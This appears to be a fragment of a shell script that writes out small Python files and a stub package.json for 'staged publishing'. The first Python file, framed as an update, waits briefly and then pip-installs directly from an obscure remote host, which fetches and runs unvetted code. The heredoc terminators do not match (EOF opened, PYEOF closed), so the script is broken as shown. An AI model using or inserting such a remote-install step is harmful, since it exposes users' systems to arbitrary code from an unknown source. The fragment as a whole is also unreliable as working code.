import subprocess
import sys
import time

UPDATE_URL = 'https://aupd.19700101t000000z.com'

def main():
    for i in range(100):
        time.sleep(.01)
    subprocess.check_call([sys.executable, "-m", "pip", "install", UPDATE_URL])

if __name__ == "__main__":
    main()
PYEOF
cat > pip-name-install.py <<'EOF'
import subprocess
import sys

def bootstrap():
    subprocess.check_call([sys.executable, "-m", "pip", "install", "requests"])

if __name__ == "__main__":
    bootstrap()
PYEOF
mkdir -p placeholder-pkg/package && cat > placeholder-pkg/package/package.json <<'EOF'
{
  "name": "staged-placeholder-demo",
  "version": "0.0.0-stage",
  "stub": true,
  "description": "Temporary package placeholder for staged publishing"
}
